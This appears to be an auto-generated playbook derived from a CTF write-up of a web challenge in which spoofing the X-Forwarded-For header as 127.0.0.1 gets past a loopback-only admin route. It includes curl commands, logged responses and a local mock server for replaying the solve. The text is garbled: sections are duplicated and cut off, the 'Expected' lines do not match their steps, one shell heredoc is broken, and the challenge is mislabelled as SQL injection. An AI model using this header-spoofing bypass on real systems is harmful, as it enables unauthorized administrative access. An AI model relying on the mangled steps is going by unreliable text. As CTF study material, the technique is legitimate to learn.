# Forwarded Misgivings: Web Exploitation (web track day 23, played on event day 27, 2026-10-27)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F217016D9A99FE6A`
> Repository: MFisher14/2026-Huntress-CTF-Writeups
> Original path: day-27/web-day-23-forwarded-misgivings.md
> Source: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-27/web-day-23-forwarded-misgivings.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Prompt (the same in all three modes, from each start.json): The app believes whatever the proxy whispers in its ear. Whisper the right header and stroll down the protected path as an insider. Delivered: no file. targets[] holds one URL per target, each on its own random subdomain of .2026.huntress.ctf.games, served from behind Cloudflare (Server: cloudflare in every saved response). artifact in each question is just the target's name ("Target 1"). The base and Time Trial each had one target. The Mastery had five. Questions (one per target, all of the same form): The base and Time Trial ask proof-1 only. The Mastery asks proof-1 to proof-5, with set 1 to 5, one set per target. No start carried a deadline. All three starts came back with deadline: null, and the timed ones with run_for_time: false and hall_of_fame_eligible: false: regular attempts, under the standing start=regular choice. T

## Concept

Prompt (the same in all three modes, from each start.json): The app believes whatever the proxy whispers in its ear. Whisper the right header and stroll down the protected path as an insider. Delivered: no file. targets[] holds one URL per target, each on its own random subdomain of .2026.huntress.ctf.games, served from behind Cloudflare (Server: cloudflare in every saved response). artifact in each question is just the target's name ("Target 1"). The base and Time Trial each had one target. The Mastery had five. Questions (one per target, all of the same form): The base and Time Trial ask proof-1 only. The Mastery asks proof-1 to proof-5, with set 1 to 5, one set per target. No start carried a deadline. All three starts came back with deadline: null, and the timed ones with run_for_time: false and hall_of_fame_eligible: false: regular attempts, under the standing start=regular choice. T

## Objective

Reproduce the documented solution for Forwarded Misgivings: Web Exploitation (web track day 23, played on event day 27, 2026-10-27) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 3. The solve path by hand
- 3. The solve path by hand (command 2)
- 3. The solve path by hand (command 3)
- 4. How the solver does it

## Tools

curl, python, file, git

## Phases

### exploitation: 3. The solve path by hand

The targets are gone. The requests below are taken from the saved request logs (web_l1/proof_hunt-proof-1.json in the base folder and under time_trial/, and mastery/helper_t5_log.json). Response bodies are stored base64-encoded in those logs. The route names are variant-specific. Step 1: the landing page. GET / on the base target returned a page titled "Header House · Micronaut". It said the visitor is signed in as an "Analyst" with "Standard workspace access", and that "Administrative actions s

Documented artifact:
GET /api/clues
200 {"framework":"Micronaut","feature_route":"/action-19a740","current_role":"analyst","deployment":"trusted_reverse_proxy"}

**Expected:** returned a page titled "Header House · Micronaut".

### exploitation: 3. The solve path by hand (command 2)

The targets are gone. The requests below are taken from the saved request logs (web_l1/proof_hunt-proof-1.json in the base folder and under time_trial/, and mastery/helper_t5_log.json). Response bodies are stored base64-encoded in those logs. The route names are variant-specific. Step 1: the landing page. GET / on the base target returned a page titled "Header House · Micronaut". It said the visitor is signed in as an "Analyst" with "Standard workspace access", and that "Administrative actions s

Documented artifact:
GET /action-19a740
403 {"error":"loopback_only","evaluated_client":"{target_ip}"}

**Expected:** returned a page titled "Header House · Micronaut".

### exploitation: 3. The solve path by hand (command 3)

The targets are gone. The requests below are taken from the saved request logs (web_l1/proof_hunt-proof-1.json in the base folder and under time_trial/, and mastery/helper_t5_log.json). Response bodies are stored base64-encoded in those logs. The route names are variant-specific. Step 1: the landing page. GET / on the base target returned a page titled "Header House · Micronaut". It said the visitor is signed in as an "Analyst" with "Standard workspace access", and that "Administrative actions s

Documented artifact:
GET /action-19a740
X-Forwarded-For: 127.0.0.1

200 {"ok":true,"effect":"proxy_trust_admin_bypass","evaluated_client":"127.0.0.1","evidence":"proof_"}

**Expected:** returned a page titled "Header House · Micronaut".

### exploitation: 4. How the solver does it

Layer 1: solvers/web/proof_hunt.py. tools/web_open.py loads it by name, calls solve_targets(targets, ctx), keeps only values matching ^proof_[0-9a-f]{32}$, writes them to web_l1_answers.json and banks them with tools/verify.py --answers web_l1_answers.json. For that reason each verdict row has "kind":"manual", even though no person typed the answer. The answering piece is generic. It is the "access" reader of wave 7, _header_items(). For every same-host path that answered 401 or 403 (at most HEA

```bash
/submit-f092e3 destructive= True trusted_fatal= False
/action-19a740 destructive= False trusted_fatal= False
/inspect-2d6a00 destructive= False trusted_fatal= False
```

### analysis: 8. Reproduce offline

The targets are gone, so a replay can only decode the saved logs and run the shipped hunt against a local stand-in. Work on a copy. Nothing below contacts the Game Master or any target, and nothing writes into the repository's challenges/ folder. 1. Copy the attempt and decode the request log. Proofs are masked in the output. Entry 3 is /api/clues, entry 4 the 403, and entry 33 the X-Forwarded-For request that returned the proof. The same command works on /tmp/fm-copy/time_trial/web_l1/proof_hun

```bash
cd ~/huntress-ctf
rm -rf /tmp/fm-copy && cp -R challenges/day-23/web-exploitation-day-23-forwarded-misgivings /tmp/fm-copy
cd /tmp && ~/huntress-ctf/.venv/bin/python -I -c '
import json, base64, re, sys, urllib.parse
for i, r in enumerate(json.load(open(sys.argv[1]))):
    extra = {k: v for k, v in r["request_headers"].items() if k != "User-Agent"}
    body = base64.b64decode(r.get("body") or "").decode("utf-8", "replace")
    body = re.sub(r"proof_[0-9a-f]{32}", "proof_", body)
    u = urllib.parse.urlsplit(r["url"])
    print(i, r["method"], urllib.parse.unquote(u.path + ("?" + u.query if u.query else "")), extra or "",
          r["status"], body[:110].replace("\n", " "))
' /tmp/fm-copy/web_l1/proof_hunt-proof-1.json
```

**Expected:** output.

### analysis: 8. Reproduce offline (command 2)

The targets are gone, so a replay can only decode the saved logs and run the shipped hunt against a local stand-in. Work on a copy. Nothing below contacts the Game Master or any target, and nothing writes into the repository's challenges/ folder. 1. Copy the attempt and decode the request log. Proofs are masked in the output. Entry 3 is /api/clues, entry 4 the 403, and entry 33 the X-Forwarded-For request that returned the proof. The same command works on /tmp/fm-copy/time_trial/web_l1/proof_hun

```bash
cat > /tmp/fm-mock.py Open workspace notes', "text/html")
        if path == "/api/clues":
            return self.send(200, json.dumps({"framework": "Micronaut", "feature_route": FEATURE,
                                              "current_role": "analyst", "deployment": "trusted_reverse_proxy"}))
        if path == FEATURE:
            if (self.headers.get("X-Forwarded-For") or "").split(",")[0].strip() == "127.0.0.1":
                return self.send(200, json.dumps({"ok": True, "effect": "proxy_trust_admin_bypass",
                                                  "evaluated_client": "127.0.0.1", "evidence": PROOF}))
            return self.send(403, '{"error":"loopback_only","evaluated_client":"{target_ip}"}')
        return self.send(404, '{"error":"not_found"}')
    def log_message(self, *a): pass
print("serving", FEATURE, "proof", PROOF, flush=True)
ThreadingHTTPServer(("127.0.0.1", PORT), H).serve_forever()
EOF
cd /tmp
~/huntress-ctf/.venv/bin/python -I /tmp/fm-mock.py 8765 /action-19a740 > /tmp/fm-mock1.log 2>&1 &
~/huntress-ctf/.venv/bin/python -I /tmp/fm-mock.py 8766 /submit-f092e3 > /tmp/fm-mock2.log 2>&1 &
```

**Expected:** output.

### analysis: 8. Reproduce offline (command 3)

The targets are gone, so a replay can only decode the saved logs and run the shipped hunt against a local stand-in. Work on a copy. Nothing below contacts the Game Master or any target, and nothing writes into the repository's challenges/ folder. 1. Copy the attempt and decode the request log. Proofs are masked in the output. Entry 3 is /api/clues, entry 4 the 403, and entry 33 the X-Forwarded-For request that returned the proof. The same command works on /tmp/fm-copy/time_trial/web_l1/proof_hun

```bash
T=http://127.0.0.1:8765
curl -s "$T/api/clues"
curl -s -o /dev/null -w '%{http_code}\n' "$T/action-19a740"     # 403
curl -s -H 'X-Forwarded-For: 127.0.0.1' "$T/action-19a740"       # 200 with "evidence"
```

**Expected:** output.

## Lessons Learned

- The base proof sat in hand for 42.5 s.
- proof_hunt had the proof at 09:00:18.5 (bank_ready), about 4.5 s before the scoreboard's first solve (09:00:23).
- The untimed bank was held for 42.477 s, with the logged reason "a clock is running in another process".
- Once sent, the bank took about 1.15 s (took_s 43.627 minus held_s 42.477), so on the logged numbers CORRECT would have landed near 09:00:19.7: the wait cost the base's first blood.
- It also delayed the Time Trial and the Mastery, because neither can start before the base is CORRECT.
- This was the largest single cost of the day for this challenge.

## Source

- Repository: `MFisher14/2026-Huntress-CTF-Writeups`
- Path: `day-27/web-day-23-forwarded-misgivings.md`
- Commit: `d54cf74a9a537b65648efc7ae6996738cbc10914`
- URL: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-27/web-day-23-forwarded-misgivings.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
